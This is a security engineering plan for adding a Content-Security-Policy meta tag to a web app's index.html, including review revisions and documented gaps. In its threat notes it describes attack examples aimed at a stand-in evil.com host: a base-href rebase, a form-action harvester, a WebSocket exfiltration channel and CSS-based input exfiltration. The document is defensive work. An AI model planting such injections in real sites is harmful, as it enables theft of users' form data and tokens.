# Plan: feat(security) — Add CSP `<meta>` to index.html as XSS defense-in-depth

**Task ID:** 86c9vwg5h
**Branch:** `86c9vwg5h/csp-meta-tag`
**Status:** IMPLEMENTED (with revisions from adversarial review passes v1, v2, v3, and v4 — see end of file)

## Summary

Add a `<meta http-equiv="Content-Security-Policy">` tag to `frontend/index.html` as a baseline browser-side defense against XSS. The motivation is the regression that pass v8 of the gallery PR adversarial review caught (commit `d067391`): a `dangerouslySetInnerHTML` sink that injected unescaped editor content into an ld+json `<script>` body. The specific sink was fixed; this task installs a wider net so the next sink that slips through code review is contained.

This is a **stopgap**. The follow-up task `86c9vwgbh` (POSTPRODUCTION nice to have) migrates the policy to a Cloudflare Transform Rule once Cloudflare is in front of prod, which unlocks directives that `<meta>` ignores (`frame-ancestors`, `report-to`, `sandbox`).

## Proposed policy (single line in the tag, expanded here for review)

```
default-src 'self';
script-src 'self';
style-src 'self' https://fonts.googleapis.com 'unsafe-inline';
font-src 'self' https://fonts.gstatic.com;
img-src 'self' data: blob: https:;
connect-src 'self' ws: wss:;
```

Per directive, justification:

- **`default-src 'self'`** — catch-all fallback for any resource type not enumerated below.
- **`script-src 'self'`** — only scripts from this origin (the `/src/main.tsx` entry, Vite's HMR client). No inline `<script>` execution. The lone inline `<script type="application/ld+json">` in `PublicServiceDetailPage.tsx` is *data*, not executed JS, so it's not affected by `script-src` (verified in v9).
- **`style-src 'self' https://fonts.googleapis.com 'unsafe-inline'`** — own styles + Google Fonts CSS. `'unsafe-inline'` is required because Tailwind 4 and shadcn/Radix inject styles via `<style>` tags and `style="..."` attributes at runtime (Dialog transitions, Tooltip positioning, etc.). Acceptance criteria #4 calls for trying without it first; the realistic expectation is we end up needing it.
- **`font-src 'self' https://fonts.gstatic.com`** — Inter `.woff2` files. Google serves them from `fonts.gstatic.com`.
- **`img-src 'self' data: blob: https:`** — local uploads (`/media/...`), inline `data:` images (Vite generates some), `blob:` URLs for `URL.createObjectURL` previews (gallery file pickers, hero/image block previews), and any `https:` for editor-supplied `external_url` on gallery images and other arbitrary external URLs in block content.
- **`connect-src 'self' ws: wss:`** — same-origin fetch / XHR (API + media), plus WebSocket schemes for Vite HMR in dev. `ws:`/`wss:` schemes are intentionally permissive in the meta version; the Cloudflare prod policy will tighten to the actual hostname.

**Not in this meta** (intentional, documented):
- `frame-ancestors 'none'` — browsers ignore this directive when set via `<meta>`. The Cloudflare task adds it as an HTTP header (and `X-Frame-Options: DENY` as redundant legacy).
- `report-to` / `report-uri` — also requires HTTP header. No violation reporting from this stopgap.
- `Strict-Transport-Security`, `Permissions-Policy`, `Referrer-Policy` — all HTTP-only.

## Steps

1. **Edit `frontend/index.html`** — add the meta tag inside `<head>`, immediately after `<meta charset>` (the meta should come early so the browser starts enforcing as soon as possible). _v2 update: the `<link rel="preconnect">` lines mentioned in earlier revisions of this plan have been removed — they were violating `connect-src`. See "Removed in v2" below._

2. **Restart Vite dev server** (`docker compose restart frontend`) so the page reloads with the new meta. Open DevTools → Console / Security tab.

3. **Smoke-test routes** (acceptance criterion #3). Walk through with the console open, watching for `Refused to load/execute/connect ... violates the following Content Security Policy directive` errors:
   - Login (`/login`)
   - Dashboard (`/`)
   - Settings (`/settings`)
   - Pages editor with a gallery block: open, upload an image, edit alt/caption, set cover, reorder, delete, add an external URL
   - Pages public render (`/p/<tenant>/<workspace>/<locale>/pages/<slug>/`)
   - Services list + detail public render (the ld+json sink lives here — verify the SEO block still renders + the `<script type="ld+json">` doesn't trip script-src)
   - Bookings flow (public booking + admin appointments view)
   - 2FA setup modal — `Setup2FAModal.tsx` uses `QRCodeSVG` from `qrcode.react`, which renders an inline `<svg>` element (NOT a `<img src="data:...">`); inline `<svg>` is part of the DOM and not subject to `img-src` at all. Verify the modal opens, the QR renders, scanning produces a working TOTP code in the authenticator app.
   - Hijack flow if accessible

4. **Resolve any console CSP violations**:
   - If `'unsafe-inline'` ends up unnecessary in `style-src`, drop it and document why we *could* drop it.
   - If a new violation appears (e.g., an unforeseen CDN), add the minimum host needed and document why.

5. **Document in `docs/ARCHITECTURE.md`** — new Decision row pointing at:
   - The exact policy.
   - Why it's only a stopgap (meta limitations).
   - Cross-reference to task `86c9vwgbh` for the Cloudflare migration.
   - Note the gaps (`frame-ancestors`, reporting, HTTP-only headers).

6. **Commit + push** the branch.

## Files to create/modify

- `frontend/index.html` — add the meta tag.
- `docs/ARCHITECTURE.md` — new Decision row.
- `docs/plans/86c9vwg5h.md` — this plan (commits alongside the change).

## Dependencies

None. No new packages.

## Risks / Considerations

- **Smoke test depth**: the policy is strict by design. Anything missed in the route walkthrough surfaces as a console error and possibly a broken feature (broken image, dead font, dropped websocket). The fallback is: notice the violation in the console, add the minimum allowance, document, retest.
- **`'unsafe-inline'` is a real weakening**: with it, a future XSS sink that inserts arbitrary HTML can also inject styles. The browser still blocks script execution, which is the main defense, but visual phishing tricks become possible. The Cloudflare task should explore CSP nonces or hashes to remove `'unsafe-inline'`.
- **No reporting**: any client-side CSP violation in prod is invisible to us. The Cloudflare task adds `report-to` to fix this; until then, we're blind to violations users encounter.
- **WebSocket scheme allowlist**: `ws: wss:` is wide. Acceptable trade-off for the stopgap given the only legitimate ws connection is dev HMR. Cloudflare task narrows to the exact hostname.
- **CSP and the SPA shell only**: this meta only covers the SPA's `index.html`. Django admin pages (under `/admin/...`) serve their own HTML and don't pick up this meta. XSS in admin pages is a separate threat surface — addressed by the Cloudflare task setting the header globally.

## Revisions after adversarial review (v1 + v2 + v3 + v4)

The as-shipped policy carries **8 directives**, not the 6 proposed above. Pass v1 added `base-uri` and `object-src`; pass v2 dropped the redundant `<link rel="preconnect">` fonts hints (they were emitting console violations against `connect-src`). Pass v3 corrected an off-by-one in the directive count narration, mirrored `X-Frame-Options: DENY` into `preview.headers` (Vite's `server.headers` doesn't carry over to `pnpm preview`), and documented four pre-existing "active gap" classes the meta CAN'T close. Pass v4 caught a self-inverting off-by-one in v3's own narration (the section claimed "three" gaps while the bullets enumerated four — same shape as the directive-count bug v3 had just fixed), restructured the `index.html` comment so the 4 data-exfil/code-exec gaps are visually separated from "other limitations" (`<meta refresh>`, frame-ancestors interim, srcdoc inheritance), and added explicit code citations (`HijackBanner.tsx:53` for the hidden CSRF input).

Final policy in `frontend/index.html`:

```
default-src 'self';
script-src 'self';
base-uri 'self';
object-src 'none';
style-src 'self' https://fonts.googleapis.com 'unsafe-inline';
font-src 'self' https://fonts.gstatic.com;
img-src 'self' data: blob: https:;
connect-src 'self' ws: wss:;
```

Per-directive notes added in revisions:

- **`base-uri 'self'`** (v1) — forbids `<base href="...">` rebasing. Closes the realistic `script-src 'self'` bypass an HTML-injection sink would otherwise have (attacker injects `<base href="https://evil.com/">` then `<script src="/main.js">` resolves against evil.com — `base-uri 'self'` blocks the rebase outright).
- **`object-src 'none'`** (v1) — bans `<object>` / `<embed>` (legacy Flash and Java applet vectors). Defense-in-depth even though modern browsers don't execute these plugins.

Documentation changes in revisions:

- HTML comment + `ARCHITECTURE.md` row clarified that Vite injects scripts before the **CSP meta** (not before `<meta charset>` as initially worded).
- `ARCHITECTURE.md` row documents the allauth gap (`/accounts/password/reset/<key>/` etc.) and the interim `X-Frame-Options: DENY` shipped via `vite.config.ts` `server.headers` (since browsers ignore `frame-ancestors` from `<meta>`).
- `frontend/index.html` comment explicitly carries the unmitigated `<meta http-equiv="refresh">` redirect note for completeness.

Removed in v2:

- `<link rel="preconnect" href="https://fonts.googleapis.com">` and `<link rel="preconnect" href="https://fonts.gstatic.com">` — per CSP3 §6.7.4 these are matched against `connect-src`, which doesn't allowlist the font hosts. The stylesheet `<link rel="stylesheet">` two lines below still works (governed by `style-src`); we drop the preconnect tags rather than widening `connect-src` because the perf delta is marginal for Inter.

Active gaps documented in v3 (NOT introduced by this PR — pre-existing classes the meta does not block, also tracked at the Cloudflare task and at the dedicated CSS-exfil ticket `86c9wth66`):

- **CSS-based input exfil** — `style-src 'unsafe-inline'` permits injected `<style>` blocks; `img-src https:` permits their `background: url(...)` to beacon any host. A future HTML-injection sink can read `<input value="...">` char-by-char via CSS attribute selectors WITHOUT executing JS. Affects CSRF tokens in hidden inputs (HijackBanner has one), OTP codes mid-entry, invite tokens if ever rendered to inputs. NOT a fix in this PR — see ClickUp `86c9wth66` for the dedicated investigation. The meta gives a false sense of safety if read as "scripts blocked = safe": this entire CSS-only XSS sub-class still works.
- **form-action exfil** — directive intentionally OMITTED so `HijackBanner.tsx`'s cross-origin POST to `${VITE_BACKEND_URL}/hijack/release/` keeps working (cross-origin in dev: localhost:8000 vs 5173). An injection sink can therefore plant `<form action="https://evil.com" method="POST">` and harvest form data on user submit. Cloudflare task lands the directive with the real prod hostname.
- **`connect-src ws: wss:` ships in prod too** — the same `index.html` is the source of `vite build`'s output. A prod XSS could open `new WebSocket("wss://evil.com")` for C2 / streaming exfil. The Cloudflare task tightens to the prod API hostname; no app-level `new WebSocket` in `frontend/src/`, so the schemes can be dropped entirely once HMR is gone.
- **`/media/` MIME enforcement is load-bearing for `script-src 'self'`** — if `/media/uploads/foo.js` were served with `Content-Type: application/javascript`, `<script src="/media/uploads/foo.js">` would pass `script-src 'self'`. Backend `CappedImageField` (`backend/api/fields.py`) extends `serializers.ImageField`, which routes uploads through Pillow's `Image.open()` — non-image uploads fail validation at the API boundary. BUT the prod static host serving `/media/` must still send `X-Content-Type-Options: nosniff` so browsers don't sniff polyglot uploads (image + JS) back into JS. Tracked in the Cloudflare task as part of the header bundle.

Other findings deferred to the Cloudflare task `86c9vwgbh`:

- Drop `ws:`/`wss:` schemes from `connect-src` in prod (no app-level `new WebSocket` exists; only Vite HMR needs it in dev).
- Narrow `img-src https:` to a tenant-configured allowlist or proxy editor-supplied `external_url` through `/media/proxy/` to neutralize a hostile editor planting tracking pixels in a tenant's public page.
- Ship `frame-ancestors 'none'` as an HTTP header (interim `X-Frame-Options: DENY` is the placeholder until then).
- Explore `style-src` nonces / hashes to remove `'unsafe-inline'` (the residual CSS-injection phishing surface).
- Add `report-to` so client-side violations in prod stop being invisible.
